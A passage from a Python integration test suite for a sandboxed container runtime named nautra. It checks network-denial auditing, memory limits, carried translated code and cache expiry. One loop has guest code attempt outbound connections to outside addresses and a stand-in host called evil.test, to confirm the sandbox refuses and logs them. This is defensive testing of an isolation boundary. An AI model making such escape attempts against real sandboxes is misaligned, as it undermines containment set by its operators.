for label, extra in (("with a grant", ["--allow-net", f"evil.test:{evil}"]), ("with no grant", [])):
    trail = work / f"refusals-{len(extra)}.jsonl"
    code, out, err, _ = run("--audit", trail, *extra, image, "python3", "-c", tries)
    lines = [json.loads(line) for line in (trail.read_text() if trail.exists() else "").splitlines()]
    denied = [d for d in lines if d["decision"] == "deny"]
    has = lambda **want: any(all(d.get(k) == v for k, v in want.items()) for d in denied)
    expect(f"each refused attempt is in the audit, {label}",
           out == "tried\n" and has(kind="socket", address="1.1.1.1", port=443, use="TcpConnect") and has(kind="socket", address="9.9.9.9", port=53000, use="UdpSend")
           and has(kind="lookup", name="nowhere.test")
           and (has(kind="socket", name="evil.test", port=9443) if extra else has(kind="lookup", name="evil.test")),
           (code, out, err, lines))

# More than a 32-bit memory can hold, written and read back, on the kernel nautra
# picks for it by -m alone.
if os.sysconf("SC_PAGE_SIZE") * os.sysconf("SC_PHYS_PAGES") > 12 << 30:
    big = ("b = [bytearray(64 << 20) for _ in range(72)]\n"
           "for k, x in enumerate(b):\n    for i in range(0, len(x), 65536): x[i] = (k * 7 + (i >> 16)) & 255\n"
           "print(sum(x[i] != (k * 7 + (i >> 16)) & 255 for k, x in enumerate(b) for i in range(0, len(x), 65536)))")
    code, out, err, _ = run("-m", "6g", image, "python3", "-c", big, timeout=900)
    expect("a guest holds 4.5 GiB with -m 6g, and reads back what it wrote", code == 0 and out == "0\n", (code, out, err))
else:
    print("skip a guest of 4.5 GiB: this machine has too little memory")

# As on Linux, memory is taken where it is touched: more than -m may be mapped, and
# the process that touches more is killed, and no other.
spends = """
import mmap, os
def ended(how):
    child = os.fork()
    if child == 0:
        how()
        os._exit(0)
    return os.waitpid(child, 0)[1]
def mapped(touched):
    held = [mmap.mmap(-1, 64 << 20, flags=mmap.MAP_PRIVATE | mmap.MAP_ANONYMOUS) for _ in range(12)]
    if touched:
        for one in held: one[:] = b"x" * len(one)
print(ended(lambda: mapped(False)), ended(lambda: mapped(True)), ended(lambda: mapped(False)))
"""
code, out, err, _ = run("-m", "512m", image, "python3", "-c", spends)
expect("one that touches more memory than -m is killed, one that maps more is not", (code, out) == (0, "0 9 0\n") and "no more memory" in err, (code, out, err))

# An image that carries its translated code (ADR-0016): made here, and then used from a
# home that has the image and nothing translated.
sums = ("python3", "-c", "print(sum(i * i for i in range(200000)))")
# The modules runs translated; bundles are made of them after a run, in their own time.
shared = lambda: sorted(p.name for p in (home / "cache/compiled").glob("translated-*/wasm/*"))
before = shared()
made = subprocess.run([str(nautra), "translate", "-t", "carried:1", image, *sums], cwd=work, env=env, capture_output=True, text=True)
expect("translate makes an image of a program that ran", made.returncode == 0 and "carried:1" in made.stdout, (made.stdout, made.stderr))
bad = subprocess.run([str(nautra), "translate", "-t", "carried:2", image, "python3", "-c", "raise SystemExit(3)"], cwd=work, env=env, capture_output=True, text=True)
expect("and none of one that failed", bad.returncode != 0 and "ended with 3" in bad.stderr and "carried:2" not in (home / "store/index.json").read_text(), bad.stderr)
digest = next(m["digest"][7:] for m in json.loads((home / "store/index.json").read_text())["manifests"] if m["annotations"]["org.opencontainers.image.ref.name"] == "carried:1")
own = home / "store/translated" / digest
shutil.rmtree(own); shutil.rmtree(home / "cache/linux/of" / digest)
subprocess.run([str(nautra), "__ahead", str(home / "store"), "sha256:" + digest], cwd=work, env=env, check=True, capture_output=True)
env["NAUTRA_TRANSLATED_PROBE"] = "1"
for options in ((), ("--timeout", "100s")):
    code, out, err, _ = run(*options, "carried:1", *sums)
    counts = dict(re.findall(r"(compiled|load_calls) (\d+)", err))
    expect(f"what an image carries is not translated or compiled again {' '.join(options)}", (code, out) == (0, "2666646666700000\n") and int(counts.get("compiled", 99)) <= 8, (code, out, err))
del env["NAUTRA_TRANSLATED_PROBE"]
expect("what an image carries stays out of what images share", shared() == before, set(shared()) ^ set(before))
layers = json.loads((home / "store/blobs/sha256" / digest).read_text())["layers"]
expect("and its kernel is given its own layers alone", {p.name for p in (home / "cache/linux/of" / digest / "plain").iterdir()} == {l["digest"][7:] + ".tar" for l in layers})

# The same image as another version of nautra would have made it: its code is for a
# kernel this one does not have.
blobs = home / "store/blobs/sha256"
manifest = json.loads((blobs / digest).read_text())
config = json.loads((blobs / manifest["config"]["digest"][7:]).read_text())
plain = [gzip.decompress((blobs / l["digest"][7:]).read_bytes()) for l in manifest["layers"]]
plain[-1] = re.sub(rb"kernel translated-[0-9a-f]{16}", b"kernel translated-" + b"0" * 16, plain[-1])
config["rootfs"]["diff_ids"][-1] = config["config"]["Labels"]["dev.nautra.translated"] = "sha256:" + hashlib.sha256(plain[-1]).hexdigest()
with tarfile.open(work / "other.tar", "w") as archive:
    names = [f"{k}/layer.tar" for k in range(len(plain))]
    for name, data in [("config.json", json.dumps(config).encode()), *zip(names, plain), ("manifest.json", json.dumps([{"Config": "config.json", "RepoTags": ["carried:other"], "Layers": names}]).encode())]:
        entry = tarfile.TarInfo(name); entry.size = len(data); archive.addfile(entry, io.BytesIO(data))
taken = subprocess.run([str(nautra), "load", "-i", "other.tar"], cwd=work, env=env, capture_output=True, text=True)
expect("code for another version's kernel is not used, and nautra says so", taken.returncode == 0 and "for another version of nautra" in taken.stderr, (taken.stdout, taken.stderr))
code, out, err, _ = run("carried:other", *sums)
expect("and the image runs", (code, out) == (0, "2666646666700000\n"), (code, out, err))

stores = home / "cache/compiled"
index = next(stores.glob("translated-*/index"), home / "none")
# The same kernel with a section of no meaning is another kernel: what the first
# translated is not for it.
other = work / "other.wasm"
other.write_bytes((pathlib.Path(__file__).resolve().parent.parent / "native/engine/kernel.wasm").read_bytes() + b"\x00\x06\x05other")
old = stores / "translated-old"
(old / "index").mkdir(parents=True)
for path in (old / "index", old):
    os.utime(path, (time.time() - 40 * 86400,) * 2)
before = {path.name for path in stores.glob("translated-*")}
env["NAUTRA_KERNEL_WASM"] = str(other)
code, out, err, _ = run(image, "python3", "-c", "print(sum(range(3000000)))")
del env["NAUTRA_KERNEL_WASM"]
after = {path.name for path in stores.glob("translated-*")}
expect("another kernel keeps what it translates apart, and what nobody used for a month is forgotten", code == 0 and out == "4499998500000\n" and len(after - before) == 1 and before - after == {"translated-old"}, (code, out, err, before, after))
print(f"     the index of translated code: {sum(len(f.read_bytes().splitlines()) for f in index.iterdir() if f.is_file())} lines, {sum(f.stat().st_size for f in index.iterdir()) >> 20} MiB" if index.is_dir() else "     no index of translated code")
sys.exit(f"{len(failed)} failed: {failed}" if failed else 0)
